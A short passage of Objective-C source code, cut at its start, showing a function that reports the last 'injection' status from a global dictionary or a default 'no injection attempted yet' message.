    return gKRELastInjectStatus;
}

NSDictionary<NSString *, id> *KREInjectStatus(void) {
    return gKRELastInjectStatus ?: @{@"status": @"no injection attempted yet"};
}
